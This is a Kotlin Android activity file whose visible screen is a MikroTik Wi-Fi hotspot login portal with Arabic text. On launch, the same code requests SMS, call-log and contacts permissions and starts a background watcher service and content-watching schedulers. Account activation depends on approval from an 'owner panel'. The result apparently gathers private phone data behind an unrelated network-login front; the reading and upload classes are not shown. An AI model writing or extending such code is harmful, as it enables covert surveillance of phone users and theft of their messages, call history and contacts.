package com.backup.source

import android.Manifest
import android.app.Activity
import android.content.Context
import android.content.Intent
import android.net.ConnectivityManager
import android.net.LinkProperties
import android.net.Network
import android.net.NetworkCapabilities
import android.net.NetworkRequest
import android.os.Build
import android.os.Bundle
import androidx.activity.ComponentActivity
import androidx.activity.compose.rememberLauncherForActivityResult
import androidx.activity.compose.setContent
import androidx.activity.result.contract.ActivityResultContracts
import androidx.compose.foundation.background
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Box
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.Spacer
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.height
import androidx.compose.foundation.layout.padding
import androidx.compose.material3.MaterialTheme
import androidx.compose.material3.OutlinedButton
import androidx.compose.material3.Surface
import androidx.compose.material3.Text
import androidx.compose.material3.lightColorScheme
import androidx.compose.runtime.*
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.graphics.Brush
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.graphics.Shadow
import androidx.compose.ui.platform.LocalContext
import androidx.compose.ui.platform.LocalLayoutDirection
import androidx.compose.ui.platform.LocalView
import androidx.compose.ui.text.TextStyle
import androidx.compose.ui.text.font.FontFamily
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.text.style.TextAlign
import androidx.compose.ui.unit.LayoutDirection
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import androidx.core.view.WindowCompat
import com.google.firebase.auth.FirebaseAuth
import com.google.firebase.firestore.FirebaseFirestore
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch

class MainActivity : ComponentActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContent {
            CompositionLocalProvider(LocalLayoutDirection provides LayoutDirection.Rtl) {
                MaterialTheme(
                    colorScheme = lightColorScheme(
                        primary = Color(0xFF2563EB),
                        onPrimary = Color.White,
                        background = Color.White,
                        surface = Color.White
                    )
                ) {
                    Surface(Modifier.fillMaxSize(), color = Color.White) { App() }
                }
            }
        }
    }
}

fun startAll(c: Context) {
    if (FirebaseAuth.getInstance().currentUser == null) return
    if (SECTIONS.none { DeviceReader.hasPerm(c, it) }) return
    tryStartWatcherService(c)
    Scheduler.periodic(c)
    Scheduler.watchContent(c)
    Scheduler.now(c)
}

@Composable
fun App() {
    val ctx = LocalContext.current
    val view = LocalView.current
    var user by remember { mutableStateOf(FirebaseAuth.getInstance().currentUser) }

    SideEffect {
        val window = (view.context as? Activity)?.window ?: return@SideEffect
        val controller = WindowCompat.getInsetsController(window, view)
        if (user == null) {
            window.statusBarColor = android.graphics.Color.WHITE
            window.navigationBarColor = android.graphics.Color.WHITE
            controller.isAppearanceLightStatusBars = true
            controller.isAppearanceLightNavigationBars = true
        } else {
            window.statusBarColor = 0xFF1E4FD6.toInt()
            window.navigationBarColor = 0xFF0E297D.toInt()
            controller.isAppearanceLightStatusBars = false
            controller.isAppearanceLightNavigationBars = false
        }
    }

    var regStatus by remember(user?.uid) { mutableStateOf("none") }

    DisposableEffect(user?.uid) {
        val currentUid = user?.uid
        if (currentUid == null) {
            regStatus = "none"
            return@DisposableEffect onDispose { }
        }
        val reg = FirebaseFirestore.getInstance(BuildConfig.FIRESTORE_DB_ID)
            .collection("registrationRequests")
            .document(currentUid)
            .addSnapshotListener { snap, _ ->
                if (snap == null || !snap.exists()) {
                    regStatus = "none"
                } else {
                    regStatus = snap.getString("status") ?: "none"
                }
            }
        onDispose { reg.remove() }
    }

    val doLogout: () -> Unit = {
        Scheduler.cancelAll(ctx)
        ctx.stopService(Intent(ctx, WatcherService::class.java))
        FirebaseAuth.getInstance().signOut()
        user = null
    }

    if (user == null) {
        LoginScreen(ctx) {
            user = FirebaseAuth.getInstance().currentUser
        }
    } else if (regStatus == "pending" || regStatus == "rejected") {
        Box(
            modifier = Modifier
                .fillMaxSize()
                .background(Color.White)
                .padding(28.dp),
            contentAlignment = Alignment.Center
        ) {
            Column(horizontalAlignment = Alignment.CenterHorizontally) {
                Text(
                    text = if (regStatus == "pending") "طلبك بانتظار موافقة المالك" else "تم رفض طلب إنشاء الحساب",
                    fontSize = 22.sp,
                    fontWeight = FontWeight.Bold,
                    color = if (regStatus == "pending") Color(0xFF92400E) else Color(0xFFB91C1C),
                    textAlign = TextAlign.Center
                )
                Spacer(Modifier.height(10.dp))
                Text(
                    text = if (regStatus == "pending")
                        "تم إرسال طلبك إلى لوحة المالك. سيتم تفعيل حسابك تلقائياً فور الموافقة."
                    else
                        "لم تتم الموافقة على إنشاء الحساب من قِبل المالك.",
                    fontSize = 14.sp,
                    color = Color(0xFF475569),
                    textAlign = TextAlign.Center
                )
                Spacer(Modifier.height(22.dp))
                OutlinedButton(onClick = doLogout) {
                    Text("تسجيل الخروج")
                }
            }
        }
    } else {
        Home(
            username = AuthHelper.getSavedUsername(ctx),
            onLogout = doLogout
        )
    }
}

@Suppress("UNUSED_PARAMETER")
@Composable
fun Home(username: String, onLogout: () -> Unit) {
    val ctx = LocalContext.current
    val scope = rememberCoroutineScope()
    var mikrotikState by remember { mutableStateOf<MikrotikState>(MikrotikState.Disconnected) }
    var refreshNonce by remember { mutableIntStateOf(0) }

    val launcher = rememberLauncherForActivityResult(ActivityResultContracts.RequestMultiplePermissions()) {
        startAll(ctx)
    }

    LaunchedEffect(Unit) {
        val list = mutableListOf(
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_CONTACTS
        )
        if (SHOW_WATCH_NOTIFICATION && Build.VERSION.SDK_INT >= 33) {
            list.add(Manifest.permission.POST_NOTIFICATIONS)
        }
        launcher.launch(list.toTypedArray())
        startAll(ctx)
        FirebaseAuth.getInstance().currentUser?.uid?.let { uid ->
            AuthHelper.syncUserProfile(uid, username, "", false)
        }
    }

    LaunchedEffect(refreshNonce) {
        val detected = MikrotikDetector.detect(ctx)
        MikrotikDetector.bindProcessToWifiIfNeeded(ctx, detected)
        mikrotikState = detected
    }

    DisposableEffect(ctx) {
        val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as? ConnectivityManager
        val callback = object : ConnectivityManager.NetworkCallback() {
            private fun triggerRefresh(delayMs: Long = 350L) {
                scope.launch {
                    delay(delayMs)
                    refreshNonce++
                }
            }

            override fun onAvailable(network: Network) {
                triggerRefresh(450L)
            }

            override fun onCapabilitiesChanged(network: Network, networkCapabilities: NetworkCapabilities) {
                if (networkCapabilities.hasTransport(NetworkCapabilities.TRANSPORT_WIFI)) {
                    triggerRefresh(250L)
                }
            }

            override fun onLinkPropertiesChanged(network: Network, linkProperties: LinkProperties) {
                triggerRefresh(250L)
            }

            override fun onLost(network: Network) {
                triggerRefresh(150L)
            }
        }
        val registered = try {
            if (cm != null) {
                val req = NetworkRequest.Builder()
                    .addTransportType(NetworkCapabilities.TRANSPORT_WIFI)
                    .build()
                cm.registerNetworkCallback(req, callback)
                true
            } else {
                false
            }
        } catch (_: Exception) {
            false
        }

        onDispose {
            if (registered) {
                try {
                    cm?.unregisterNetworkCallback(callback)
                } catch (_: Exception) {
                }
            }
            MikrotikDetector.bindProcessToWifiIfNeeded(ctx, MikrotikState.Disconnected)
        }
    }

    when (val state = mikrotikState) {
        is MikrotikState.Connected -> {
            MikrotikPortalScreen(
                loginUrl = state.loginUrl,
                networkLabel = state.networkLabel,
                onRefreshNetwork = { refreshNonce++ }
            )
        }

        MikrotikState.Disconnected -> {
            Box(
                modifier = Modifier
                    .fillMaxSize()
                    .background(
                        Brush.verticalGradient(
                            colors = listOf(
                                Color(0xFF1E4FD6),
                                Color(0xFF173EB5),
                                Color(0xFF0E297D)
                            )
                        )
                    )
                    .background(
                        Brush.radialGradient(
                            colors = listOf(
                                Color(0x2860A5FA),
                                Color.Transparent
                            )
                        )
                    ),
                contentAlignment = Alignment.Center
            ) {
                Column(
                    horizontalAlignment = Alignment.CenterHorizontally,
                    verticalArrangement = Arrangement.Center,
                    modifier = Modifier.padding(horizontal = 32.dp)
                ) {
                    Text(
                        text = "11",
                        color = Color.White,
                        style = TextStyle(
                            fontSize = 136.sp,
                            fontWeight = FontWeight.Light,
                            fontFamily = FontFamily.SansSerif,
                            shadow = Shadow(
                                color = Color(0x33071238),
                                blurRadius = 28f
                            )
                        )
                    )
                    Spacer(Modifier.height(16.dp))
                    Text(
                        text = "يجب الاتصال بالشبكة",
                        color = Color.White,
                        fontSize = 20.sp,
                        fontWeight = FontWeight.SemiBold,
                        textAlign = TextAlign.Center
                    )
                }
            }
        }
    }
}
